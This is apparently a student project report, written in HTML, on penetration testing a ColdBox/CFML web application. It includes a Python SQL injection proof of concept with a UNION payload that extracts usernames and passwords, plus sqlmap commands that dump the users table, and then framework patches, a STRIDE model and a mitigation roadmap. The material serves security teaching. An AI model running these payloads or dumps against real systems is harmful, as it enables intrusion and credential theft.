# Minor-project-
Cold box penetration testing 
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Cyber Security Minor Project Report - ColdBox Pentesting</title>
<style>
  @page {
    size: A4;
    margin: 14mm 12mm 14mm 12mm;
  }
  body {
    font-family: Arial, Helvetica, sans-serif;
    font-size: 9pt;
    line-height: 1.45;
    color: #1e293b;
    margin: 0;
    padding: 0;
  }
  .cover-header {
    background-color: #0f172a;
    color: #ffffff;
    padding: 20px 18px;
    margin-bottom: 16px;
    border-radius: 4px;
  }
  .cover-header h1 {
    font-size: 17pt;
    margin: 0 0 4px 0;
    color: #38bdf8;
  }
  .cover-header .subtitle {
    font-size: 10pt;
    color: #94a3b8;
    margin: 0 0 10px 0;
  }
  .meta-grid {
    display: table;
    width: 100%;
    border-top: 1px solid #334155;
    padding-top: 8px;
  }
  .meta-col {
    display: table-cell;
    width: 50%;
    font-size: 8pt;
    color: #cbd5e1;
  }
  .meta-col strong { color: #f8fafc; }
  h2 {
    font-size: 11.5pt;
    color: #0f172a;
    border-left: 4px solid #0284c7;
    padding-left: 8px;
    margin: 16px 0 8px 0;
    font-weight: 700;
  }
  table {
    width: 100%;
    border-collapse: collapse;
    margin: 8px 0 12px 0;
    font-size: 8pt;
  }
  th, td {
    border: 1px solid #cbd5e1;
    padding: 5px 7px;
    text-align: left;
  }
  th {
    background-color: #f1f5f9;
    color: #0f172a;
  }
  tr:nth-child(even) td { background-color: #f8fafc; }
  .badge-high { background-color: #fee2e2; color: #b91c1c; padding: 1px 4px; border-radius: 3px; font-weight: bold; }
  .badge-med { background-color: #fef3c7; color: #b45309; padding: 1px 4px; border-radius: 3px; font-weight: bold; }
  .code-block {
    background-color: #0f172a;
    color: #e2e8f0;
    padding: 8px 10px;
    border-radius: 4px;
    font-family: Courier, monospace;
    font-size: 7.5pt;
    line-height: 1.35;
    margin: 6px 0 10px 0;
    white-space: pre-wrap;
    border-left: 3px solid #38bdf8;
  }
  .step-box {
    border: 1px solid #e2e8f0;
    background-color: #f8fafc;
    border-radius: 4px;
    padding: 8px 10px;
    margin: 8px 0 12px 0;
  }
  .step-num {
    background-color: #0284c7;
    color: #ffffff;
    font-weight: bold;
    font-size: 7.5pt;
    padding: 1px 5px;
    border-radius: 3px;
  }
  .qa-box {
    background-color: #f1f5f9;
    border: 1px solid #cbd5e1;
    border-radius: 4px;
    padding: 7px 9px;
    margin-bottom: 7px;
    font-size: 8pt;
  }
</style>
</head>
<body>

<div class="cover-header">
  <h1>Penetration Testing on ColdBox Application</h1>
  <div class="subtitle">Cyber Security Minor Project Report & Technical Implementation</div>
  <div class="meta-grid">
    <div class="meta-col">
      <strong>Target:</strong> ColdBox MVC Framework (Lucee / CFML Engine)<br>
      <strong>Standards:</strong> OWASP Top 10:2021 & PTES Guidelines
    </div>
    <div class="meta-col">
      <strong>Tooling:</strong> Python, SQLmap, Burp Suite Pro, Docker<br>
      <strong>Scope:</strong> PoC Exploits, Code Patches, STRIDE & Viva Defense
    </div>
  </div>
</div>

<h2>1. Abstract</h2>
<p>
The "Pentesting on ColdBox" project was initiated to assess the security posture of a web application built upon the ColdBox (CFML) framework. Using a hybrid testing methodology encompassing automated vulnerability scanning, manual parameter manipulation, WAF evaluation, and static source code auditing, this project identified critical application-layer weaknesses. Key findings included SQL Injection (SQLi), Reflected Cross-Site Scripting (XSS), Session Fixation, Cross-Site Request Forgery (CSRF), and Insecure Direct Object References (IDOR).
</p>
<p>
Each identified vulnerability was validated through controlled proof-of-concept exploits and paired with production-ready, framework-compliant remediation programs—such as parameterized query binding with <code>&lt;cfqueryparam&gt;</code>, context-aware output encoding, cryptographic session rotation, and anti-CSRF token verification.
</p>

<h2>2. Introduction & Objectives</h2>
<p>
<strong>Background:</strong> ColdBox is an open-source, modular MVC framework designed for building CFML web applications. Real-world deployments often introduce severe vulnerabilities through raw string query concatenation, unescaped view rendering, and improper session management.
</p>
<ul>
  <li>Perform systematic reconnaissance and route mapping across ColdBox handlers.</li>
  <li>Develop automated Python proof-of-concept (PoC) scripts to demonstrate vulnerability impact.</li>
  <li>Provide framework-level CFML source code patches to eliminate root causes.</li>
  <li>Build a STRIDE threat model and a 3-phase strategic mitigation roadmap.</li>
</ul>

<h2>3. Vulnerability Findings & Risk Assessment Matrix</h2>
<table>
  <thead>
    <tr>
      <th>Vulnerability Description</th>
      <th>OWASP Mapping</th>
      <th>CVSS v3.1</th>
      <th>Severity</th>
      <th>Target Component / Route</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>SQL Injection (UNION / Error-based)</strong></td>
      <td>A03:2021 – Injection</td>
      <td>8.6</td>
      <td><span class="badge-high">High</span></td>
      <td><code>/index.cfm?event=user.detail&id=</code></td>
    </tr>
    <tr>
      <td><strong>Session Fixation</strong></td>
      <td>A07:2021 – Identification & Auth</td>
      <td>7.5</td>
      <td><span class="badge-high">High</span></td>
      <td><code>/index.cfm?event=security.doLogin</code></td>
    </tr>
    <tr>
      <td><strong>Insecure Direct Object Reference (IDOR)</strong></td>
      <td>A01:2021 – Broken Access Control</td>
      <td>6.5</td>
      <td><span class="badge-med">Medium</span></td>
      <td><code>/index.cfm?event=profile.view&userID=</code></td>
    </tr>
    <tr>
      <td><strong>Reflected Cross-Site Scripting (XSS)</strong></td>
      <td>A03:2021 – Injection</td>
      <td>6.1</td>
      <td><span class="badge-med">Medium</span></td>
      <td><code>/index.cfm?event=search.results&q=</code></td>
    </tr>
    <tr>
      <td><strong>Cross-Site Request Forgery (CSRF)</strong></td>
      <td>A01:2021 – Broken Access Control</td>
      <td>5.4</td>
      <td><span class="badge-med">Medium</span></td>
      <td><code>/index.cfm?event=user.updateEmail</code></td>
    </tr>
  </tbody>
</table>

<h2>4. Step-by-Step Exploits & Source Code Patches</h2>

<div class="step-box">
  <span class="step-num">Step 1</span> <strong>Target Enumeration Script (coldbox_recon.py)</strong>
  <div class="code-block">import requests
target_url = "http://target-coldbox-app.local"
common_routes = ["/index.cfm", "/index.cfm?event=main.index", "/index.cfm?event=user.detail&id=1", "/lucee/admin/web.cfm"]
for route in common_routes:
    res = requests.get(f"{target_url}{route}")
    print(f"[{res.status_code}] Found Endpoint: {target_url}{route}")</div>
</div>

<div class="step-box">
  <span class="step-num">Step 2</span> <strong>SQL Injection Exploit & CFML Patch</strong>
  <div class="code-block"># Exploit PoC (sqli_exploit.py)
import requests
target = "http://target-coldbox-app.local/index.cfm"
payload = "' UNION SELECT 1, username, password, email, 5 FROM users--"
res = requests.get(target, params={'event': 'user.detail', 'id': payload})
print(res.text[:250])</div>
  <div class="code-block">&lt;!--- Remediated Model (models/UserService.cfc) ---&gt;
component {
    public query function getUserByID( required numeric userId ) {
        var q = new Query();
        q.setSql("SELECT user_id, username, email, role FROM users WHERE user_id = :uid");
        q.addParam( name="uid", value=arguments.userId, cfsqltype="cf_sql_integer" );
        return q.execute().getResult();
    }
}</div>
</div>

<div class="step-box">
  <span class="step-num">Step 3</span> <strong>Reflected XSS Patch (views/search/results.cfm)</strong>
  <div class="code-block">&lt;cfoutput&gt;
    &lt;div class="search-container"&gt;
        &lt;h2&gt;Search Results&lt;/h2&gt;
        &lt;p&gt;You searched for: &lt;strong&gt;#encodeForHTML( rc.q )#&lt;/strong&gt;&lt;/p&gt;
    &lt;/div&gt;
&lt;/cfoutput&gt;</div>
</div>

<div class="step-box">
  <span class="step-num">Step 4</span> <strong>Session Fixation Remediation (handlers/Security.cfc)</strong>
  <div class="code-block">function doLogin( event, rc, prc ) {
    if ( userService.validateUser( rc.username, rc.password ) ) {
        sessionRotate(); // Invalidate old session identifier and rotate token
        session.userIsLoggedIn = true;
        session.username       = rc.username;
        relocate( "main.dashboard" );
    }
}</div>
</div>

<div class="step-box">
  <span class="step-num">Step 5</span> <strong>CSRF Defense Implementation (views/user/settings.cfm)</strong>
  <div class="code-block">&lt;cfoutput&gt;
    &lt;form action="#event.buildLink('user.updateEmail')#" method="POST"&gt;
        &lt;input type="hidden" name="csrf_token" value="#csrfToken()#"&gt;
        &lt;input type="email" name="email" placeholder="New Email Address" required&gt;
        &lt;button type="submit"&gt;Update Email&lt;/button&gt;
    &lt;/form&gt;
&lt;/cfoutput&gt;</div>
</div>

<h2>5. Toolchain Manual (SQLmap & Burp Suite)</h2>
<div class="code-block"># SQLmap Injection & Table Dump
sqlmap -u "http://target-coldbox-app.local/index.cfm?event=user.detail&id=1*" --batch --dbms="MySQL" --level=3 --risk=2
sqlmap -u "http://target-coldbox-app.local/index.cfm?event=user.detail&id=1" -D coldbox_db -T users -C username,password,email --dump</div>

<h2>6. STRIDE Threat Model Matrix</h2>
<table>
  <thead>
    <tr><th>Threat Category</th><th>Target Component</th><th>Vulnerability</th><th>Countermeasure</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Spoofing</strong></td><td>Login Handler</td><td>Session token fixation</td><td><code>sessionRotate()</code>, HTTPS flags</td></tr>
    <tr><td><strong>Tampering</strong></td><td>Parameter Routing</td><td>SQL command execution</td><td><code>&lt;cfqueryparam&gt;</code> binding</td></tr>
    <tr><td><strong>Repudiation</strong></td><td>User Management</td><td>Lack of audit logging</td><td>LogBox interceptors</td></tr>
    <tr><td><strong>Information Disclosure</strong></td><td>Error Handler</td><td>Stack traces exposed</td><td>Custom error view in <code>Coldbox.cfc</code></td></tr>
    <tr><td><strong>Denial of Service</strong></td><td>Search Endpoint</td><td>Unindexed wildcard queries</td><td>Rate limiting & DB indexing</td></tr>
    <tr><td><strong>Elevation of Privilege</strong></td><td>Profile View</td><td>IDOR flaw</td><td><code>cbsecurity</code> role authorization</td></tr>
  </tbody>
</table>

<h2>7. Viva Voce & Defense Q&A</h2>
<div class="qa-box">
  <strong>Q1: Why does &lt;cfqueryparam&gt; stop SQL Injection completely?</strong><br>
  <strong>Answer:</strong> It converts dynamic values into pre-compiled database bind variables (Java <code>PreparedStatement</code>). The engine processes input strictly as literal data, neutralizing command execution.
</div>
<div class="qa-box">
  <strong>Q2: What is the difference between session hijacking and session fixation?</strong><br>
  <strong>Answer:</strong> Session hijacking steals an active token <em>after</em> login. Session fixation forces a known token onto a victim <em>before</em> login, allowing access once the victim authenticates.
</div>

<h2>8. Strategic Mitigation Roadmap</h2>
<table>
  <thead>
    <tr><th>Phase & Timeline</th><th>Core Objective</th><th>Deliverables</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Phase 1: Containment</strong> (0–72 Hrs)</td><td>Neutralize critical injection vectors</td><td>Enforce <code>&lt;cfqueryparam&gt;</code>, apply <code>sessionRotate()</code>, deploy WAF rules.</td></tr>
    <tr><td><strong>Phase 2: Hardening</strong> (1–3 Weeks)</td><td>Systematic code refactoring</td><td>Implement <code>encodeForHTML()</code>, <code>csrfVerify()</code>, and <code>SameSite=Strict</code>.</td></tr>
    <tr><td><strong>Phase 3: DevSecOps</strong> (30+ Days)</td><td>Continuous governance</td><td>Integrate SAST/DAST tools into CI/CD pipelines.</td></tr>
  </tbody>
</table>

<h2>9. References</h2>
<ol style="font-size: 7.5pt;">
  <li><strong>OWASP Foundation.</strong> (2021). <em>OWASP Top 10:2021 Web Application Security Risks</em>.</li>
  <li><strong>NIST.</strong> (2008). <em>Technical Guide to Information Security Testing and Assessment</em> (SP 800-115).</li>
  <li><strong>Ortus Solutions.</strong> (2024). <em>ColdBox Platform Documentation & Security Manual</em>.</li>
</ol>

</body>
</html>

